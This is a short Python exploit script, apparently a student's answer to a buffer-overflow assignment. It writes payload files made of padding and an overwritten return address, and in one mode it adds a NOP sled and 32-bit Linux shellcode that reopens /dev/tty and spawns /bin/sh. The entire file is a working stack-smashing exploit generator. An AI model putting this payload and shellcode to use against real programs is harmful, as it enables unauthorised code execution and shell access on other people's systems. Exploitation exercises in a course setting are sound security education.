import sys


# Shellcode provided in the assignment.
shellcode = b"\x31\xc0\x31\xdb\xb0\x06\xcd\x80\x53\x68/tty\x68/dev\x89\xe3\x31\xc9\x66\xb9\x12\x27\xb0\x05\xcd\x80\x31\xc0\x50\x68//sh\x68/bin\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"


def main():
    if len(sys.argv) < 2:
        print("Usage:")
        print("  python3 attack.py <target_addr>")
        print("  python3 attack.py shellcode <guessed_addr>")
        sys.exit(1)

    padding = b"A" * 20

    if sys.argv[1] == "shellcode":
        if len(sys.argv) < 3:
            print("Usage: python3 attack.py shellcode <guessed_addr>")
            sys.exit(1)

        # Read the hex address and put its bytes in little-endian order.
        address = int(sys.argv[2], 16)
        address_bytes = address.to_bytes(4, "little")

        nops = b"\x90" * 256
        payload = padding + address_bytes + nops + shellcode
        filename = "shell_string"
    else:
        address = int(sys.argv[1], 16)
        address_bytes = address.to_bytes(4, "little")

        payload = padding + address_bytes
        filename = "attack_string"

    # Write the payload as raw bytes.
    with open(filename, "wb") as output_file:
        output_file.write(payload)


if __name__ == "__main__":
    main()

